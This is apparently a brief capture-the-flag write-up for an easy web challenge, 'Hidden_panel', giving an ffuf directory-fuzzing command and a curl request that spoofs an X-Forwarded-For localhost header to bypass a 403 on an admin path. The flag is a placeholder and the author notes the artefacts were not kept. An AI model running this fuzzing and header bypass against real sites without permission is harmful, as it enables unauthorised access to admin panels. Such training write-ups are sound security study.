---
title: "Hidden_panel"
ctf: "SecLeaf Q2 CTF 2026"
date: 2026-05-23
category: web
difficulty: easy
points: 100
flag_format: "SecLeaf{...}"
author: "CL4Y"
---

# Hidden_panel

## Summary

Admin/dev panel hidden behind an obvious path (`/admin`, `/panel`, `/dashboard`) or a header-toggled view (`X-Forwarded-For: 127.0.0.1`). Hit it, get the flag.

## Solution

```bash
# Common admin paths
ffuf -u "$URL/FUZZ" -w SecLists/Discovery/Web-Content/common.txt -mc 200,302

# If 403 on found path, try IP header bypass
curl -H "X-Forwarded-For: 127.0.0.1" "$URL/admin"
```

> Artefacts for this challenge weren't preserved locally. Re-run the recon to recover the exact path.

## Flag

```
SecLeaf{...}
```

> Flag value not captured offline — confirm against the original submission.
